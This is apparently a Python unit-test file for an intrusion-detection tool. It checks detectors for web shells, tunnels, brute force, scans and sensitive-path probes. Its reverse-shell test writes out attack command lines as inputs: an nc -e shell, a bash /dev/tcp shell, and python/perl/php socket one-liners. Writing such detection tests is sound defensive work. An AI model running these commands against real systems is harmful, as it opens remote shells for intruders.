import json, os, random, shutil, sys, tempfile, unittest
from pathlib import Path
HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent)); sys.path.insert(0, str(HERE))
from charter_shield import config, signatures as sig
from charter_shield.auditlog import AuditLog
from charter_shield.detect import Detector
from charter_shield.firewall import NullFirewall
from charter_shield.gate import Gate
from test_shield import CFG, FakeHost, rules


def fixtures(name):
    return [json.loads(l) for l in (HERE / "fixtures" / f"{name}.jsonl").read_text().splitlines() if l.strip()]


def base(p):
    return p.replace("\\", "/").rsplit("/", 1)[-1]


class V2(unittest.TestCase):
    def setUp(self):
        self.cfg = config.build(CFG)
        self.det = Detector(self.cfg)

    def fresh(self):
        return Detector(self.cfg)

    def feed(self, kind, evs):
        return [d for e in evs for d in getattr(self.det, kind)(*e)]

    # ---- ThreatDefence 上游測試資料 ----
    def test_fx_ua(self):
        for f in fixtures("web_artex_user_agent"):
            got = "agent_signature" in rules(self.fresh().web(0, "198.51.100.5", "/", 200, False, f["event"]["cs-user-agent"]))
            self.assertEqual(got, f["expected"], f["name"])

    def test_fx_paths(self):
        for f in fixtures("web_artex_placeholder_probe_paths"):
            e = f["event"]; p = e["cs-uri-stem"] + ("?" + e["cs-uri-query"] if "cs-uri-query" in e else "")
            self.assertEqual("agent_signature" in rules(self.fresh().web(0, "198.51.100.5", p, 404)), f["expected"], f["name"])

    def test_fx_tunnel(self):
        for f in fixtures("proc_creation_frp_or_nps_tunnel_client"):
            e = f["event"]; n = base(e["Image"])
            got = "tunnel" in rules(self.fresh().proc(0, 9, 1, "alice", n, e["CommandLine"].split()))
            # 刻意不同：本工具原本就把 frps 伺服器端也列為通道
            self.assertEqual(got, True if n == "frps" else f["expected"], f["name"])

    def test_fx_web(self):
        for f in fixtures("proc_creation_lnx_web_service_spawns_shell_or_downloader"):
            e = f["event"]
            got = "web_spawn" in rules(self.fresh().proc(0, 9, 1, e["User"], base(e["Image"]), e["CommandLine"].split(), (base(e["ParentImage"]),)))
            self.assertEqual(got, f["expected"], f["name"])

    def test_fx_jsp(self):
        for f in fixtures("file_event_artex_jsp_webshell_names"):
            out = self.fresh().newfile(0, f["event"]["TargetFilename"].replace("\\", "/"))
            self.assertEqual(bool(out and "source" in out[0]), f["expected"], f["name"])

    # ---- 其他移植 ----
    def test_reverse(self):
        cases = [("nc", "nc 192.0.2.9 4444 -e /bin/bash", "sigma_nc"),
                 ("python3", "python3 -c import socket,os,pty;s=socket.socket();s.connect(a);pty.spawn(x)", "sigma_py"),
                 ("perl", "perl -e use Socket;connect(S);open(STDIN);exec(x)", "sigma_perl"),
                 ("php", "php -r fsockopen(a);exec(sh)", "sigma_php"),
                 ("bash", "bash -c bash -i >& /dev/tcp/192.0.2.9/4444 0>&1", "sigma_rev")]
        for prog, cmd, k in cases:
            out = self.fresh().proc(0, 9, 1, "alice", prog, cmd.split())
            self.assertEqual(out[0]["source"], sig.CREDIT[k])
        self.assertEqual(self.det.proc(0, 9, 1, "alice", "nc", ["nc", "-z", "h", "22"]), [])
        self.assertEqual(rules(self.det.proc(0, 9, 1, "alice", "sh", ["sh"], (), True)), ["reverse_shell"])
        self.assertEqual(rules(self.det.proc(0, 10, 1, "alice", "sh", ["mkfifo", "/tmp/f"], ("nginx",))), ["reverse_shell"])

    def test_ssh_fwd(self):
        F = lambda s: sig.ssh_forwards(s.split())
        self.assertEqual(F("ssh -fNR 80:h:80 x"), {"R"})
        self.assertEqual(F("ssh -L 1:h:2 -D1080 x"), {"L", "D"})
        self.assertEqual(F("ssh -o RemoteForward=9000 x"), {"R"})
        self.assertEqual(F("ssh -iRkey -lRoot x ls -R"), set())
        self.assertEqual(self.det.proc(0, 9, 1, "alice", "ssh", ["ssh", "-L", "1:h:2", "x"])[0]["proposals"], [])
        self.assertTrue(self.det.proc(0, 10, 1, "www-data", "ssh", ["ssh", "-D", "1080", "x"])[0]["proposals"])
        self.assertIn("Florian Roth", self.det.proc(0, 11, 1, "alice", "x", ["x", "--addr", "tunnel.jp.ngrok.com"])[0]["source"])

    def test_sensitive(self):
        ps = ["/a.sql", "/.bash_history", "/.htpasswd"]
        self.assertEqual(self.feed("web", [(i, "198.51.100.5", p, 200) for i, p in enumerate(ps)]), [])
        self.assertEqual(rules(self.feed("web", [(i, "198.51.100.6", p, 404) for i, p in enumerate(ps)])), ["web_probe"])
        self.assertEqual(self.feed("web", [(i, "198.51.100.7", "/same", 404) for i in range(20)]), [])

    def test_slow(self):
        self.assertIn("slow_bruteforce", rules(self.feed("auth", [(i * 90, "198.51.100.5", f"u{i}", False) for i in range(12)])))
        self.assertEqual(rules(self.feed("syn", [(i * 10, "198.51.100.6", 100 + i) for i in range(40)])), ["slow_portscan"])
        self.assertIn("slow_web_404", rules(self.feed("web", [(i * 20, "198.51.100.7", f"/m{i}", 404) for i in range(60)])))
        evs = []
        for i in range(30):
            evs += [(i * 600, "198.51.100.8", "bob", False), (i * 600 + 5, "198.51.100.8", "bob", True)]
        self.assertNotIn("slow_bruteforce", rules(self.feed("auth", evs)))

    def test_jitter(self):
        rnd, t, evs = random.Random(2), 1000.0, []
        while t < 1200:
            t += rnd.uniform(0.2, 1.8); evs.append((t, "198.51.100.5", "/", 200, True))
        self.assertEqual(rules(self.feed("web", evs)), ["tempo_sustained"])

    def test_sync_gate(self):
        d = tempfile.mkdtemp(); log = AuditLog(d); now = [1000.0]
        g = Gate(self.cfg, log, NullFirewall(), FakeHost(), clock=lambda: now[0])
        def attempt(ip, u, ok=False):
            allow, why = g.login_check(ip, u)
            if allow:
                ds = [] if ok and ip in g.known.get(u, ()) else self.det.auth(now[0], ip, u, ok, "web", sync=True)
                g.login_done(ip, u, ok, bool(ds))
                for x in ds: g.handle(x)
            return why
        attempt("198.51.100.1", "amy", True)
        attempt("198.51.100.2", "amy"); attempt("198.51.100.3", "amy")
        self.assertEqual(attempt("198.51.100.4", "amy"), "")
        self.assertEqual(attempt("198.51.100.5", "amy"), "account_guard")
        self.assertEqual(attempt("198.51.100.1", "amy", True), "")
        self.assertTrue(g.release("amy")["ok"])
        self.assertEqual(attempt("198.51.100.5", "amy"), "")
        for _ in range(3): attempt("198.51.100.9", "bob")
        self.assertEqual(attempt("198.51.100.9", "bob"), "hold")
        self.assertEqual(g.fw.sets["ban"], {})
        for _ in range(3): self.assertTrue(g.login_check("198.51.100.20", "c")[0])
        self.assertEqual(g.login_check("198.51.100.20", "c")[1], "too_many_parallel")
        log.close(); shutil.rmtree(d)


if __name__ == "__main__":
    unittest.main()
